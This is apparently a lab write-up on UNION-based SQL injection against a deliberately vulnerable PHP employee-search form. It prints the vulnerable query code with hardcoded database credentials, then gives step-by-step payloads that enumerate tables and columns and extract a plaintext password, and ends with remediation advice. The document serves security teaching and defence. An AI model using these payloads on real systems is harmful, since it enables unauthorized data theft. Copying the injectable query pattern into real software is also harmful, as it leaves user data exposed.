# Lab 1 – Vulnerable SELECT (SQL Injection)

## Target Application

`lab1.php` takes the `search` value from a `POST` request and concatenates
it directly into a SQL query, with no sanitization or escaping:

```php
$query = "SELECT * FROM employee WHERE lname LIKE '%" . $_POST['search'] . "%';";
$conn  = new mysqli("localhost", "webapp", "!@#SqLP@55", "ddii");
$results = $conn->query($query)->fetch_all(MYSQLI_ASSOC);
```

![Find employee form](lab1_image/01_form.png)

![lab1.php source code](lab1_image/02_source_view.png)

- Form: a "Find employee" search box that feeds an `lname LIKE '%...%'` query.
- DB connection: user `webapp`, database `ddii`.
- The input is inserted inside a string literal (`'...'`) with no escaping →
  a classic **UNION-based SQL Injection**.

## Findings — Step by Step

### 1) Confirming the injection point

Submitting a `UNION SELECT` test triggered a column-count mismatch error:

```
' union select 1,2,3 #
```

![Testing column count](lab1_image/03_column_count_test_input.png)
![Column count error](lab1_image/04_column_count_error.png)

→ `Fatal error: ... The used SELECT statements have a different number of
columns in lab1.php:8`

This confirmed the injected `UNION SELECT` must match the original query's
column count — and that raw DB errors are exposed to the user.

### 2) Finding the column count

The number of columns was incremented until the query ran without error:

```
' union select 1,2,3,4,5,6 #
```

![Six columns — no error](lab1_image/05_six_columns_success.png)

→ No more error — the table has **6 columns**, and the first 3 (fname,
lname, email) are displayed on screen.

### 3) Database user, name, and version

```
' union select user(),database(),@@version,4,5,6 #
```

![Fingerprint: user, database, version](lab1_image/06_fingerprint_user_db_version.png)

→ Result:
- User: `webapp@localhost`
- Database: `ddii`
- Version: `10.11.19-MariaDB`

### 4) Listing tables (information_schema.tables)

Table names were extracted one at a time with `LIMIT 1 OFFSET n`:

```
' union select (select table_name from information_schema.tables
  where table_schema='ddii' limit 1 offset 0),database(),@@version,4,5,6 #
```

![Tables — offset 0](lab1_image/07_tables_offset0.png)
![Tables — offset 1](lab1_image/08_tables_offset1.png)
![Tables — offset 2 (empty)](lab1_image/09_tables_offset2_empty.png)

| Offset | Table name |
|---|---|
| 0 | `customers` |
| 1 | `employee` |
| 2 | *(empty — no more rows)* |

→ The database contains only **2 tables**.

### 5) Extracting the `employee` table's columns (information_schema.columns)

```
' union select (select column_name from information_schema.columns
  where table_schema='ddii' and table_name='employee' limit 1 offset 0),
  database(),@@version,4,5,6 #
```

Offset incremented from 0 to 6 to enumerate every column:

![Columns — offset 0 (fname)](lab1_image/10_columns_offset0_fname.png)
![Columns — offset 1 (lname)](lab1_image/11_columns_offset1_lname.png)
![Columns — offset 2 (email)](lab1_image/12_columns_offset2_email.png)
![Columns — offset 3 (password)](lab1_image/13_columns_offset3_password.png)
![Columns — offset 4 (id)](lab1_image/14_columns_offset4_id.png)
![Columns — offset 5 (user_agent)](lab1_image/15_columns_offset5_user_agent.png)
![Columns — offset 6 (empty)](lab1_image/16_columns_offset6_empty.png)

| Offset | Column name |
|---|---|
| 0 | `fname` |
| 1 | `lname` |
| 2 | `email` |
| 3 | `password` |
| 4 | `id` |
| 5 | `user_agent` |
| 6 | *(empty — no more rows)* |

→ The `employee` table has **6 columns**: `fname, lname, email, password,
id, user_agent`.

![employee table schema summary](lab1_image/17_employee_schema_summary.png)

### 6) Extracting a target user's ID and password

Using subqueries, the `id` was pulled from an email address, then the
`password` was pulled using that `id`:

```
' union select (select id from employee
  where email='captaindarkshade@ddii.local'),database(),@@version,4,5,6 #
```

![Extracting id from email](lab1_image/18_id_extraction.png)

→ `id = 1`

```
' union select (select password from employee where id=1),
  database(),@@version,4,5,6 #
```

![Extracting password from id](lab1_image/19_password_extraction.png)

→ **`password = password1234`**

## Summary Table

| Step | Goal | Payload | Result |
|---|---|---|---|
| 1 | Confirm the vulnerability | `' union select 1,2,3 #` | Column-count error |
| 2 | Find the column count | `' union select 1,2,3,4,5,6 #` | 6 columns, no error |
| 3 | DB user / name / version | `union select user(),database(),@@version,...` | `webapp@localhost`, `ddii`, `10.11.19-MariaDB` |
| 4 | Enumerate tables | `information_schema.tables` + offset | `customers`, `employee` |
| 5 | Enumerate columns | `information_schema.columns` + offset | `fname,lname,email,password,id,user_agent` |
| 6 | Exfiltrate data | subquery `id` → `password` | `password1234` (captaindarkshade) |

## Root Cause

- User input (`$_POST['search']`) is concatenated directly into the SQL
  string with **no validation, escaping, or parameterized query**.
- The `mysqli->query()` call does not use **prepared statements / bound
  parameters**.
- Raw database error messages (`Fatal error ... mysqli_sql_exception`) are
  shown directly to the user, giving the attacker an **oracle** (e.g. the
  column-count mismatch) that makes error/union-based enumeration easy.
- The application's DB user (`webapp`) has read access to
  `information_schema`, which enables schema discovery.

## Impact

- An attacker can read data from any table/column they are not authorized
  to access — including **plaintext passwords** here.
- Fingerprinting information (database name, DB user, version) can be
  leaked.
- Storing passwords in plaintext significantly amplifies the impact of the
  SQL injection (plaintext storage is itself a separate vulnerability).

## Remediation

1. Use **parameterized queries / prepared statements**:
   ```php
   $stmt = $conn->prepare("SELECT * FROM employee WHERE lname LIKE CONCAT('%', ?, '%')");
   $stmt->bind_param("s", $_POST['search']);
   $stmt->execute();
   ```
2. **Never show raw database error messages** to the user; return a generic
   error page and log details server-side only (`display_errors` should be
   off in production).
3. Apply **least privilege** to the application's DB user (`webapp`) —
   restrict access to `information_schema` and any tables it doesn't need.
4. Store passwords hashed with a strong algorithm (e.g. `bcrypt`/`argon2`),
   never in plaintext.
5. Add input validation and defense-in-depth measures (e.g. a WAF) as
   additional layers.
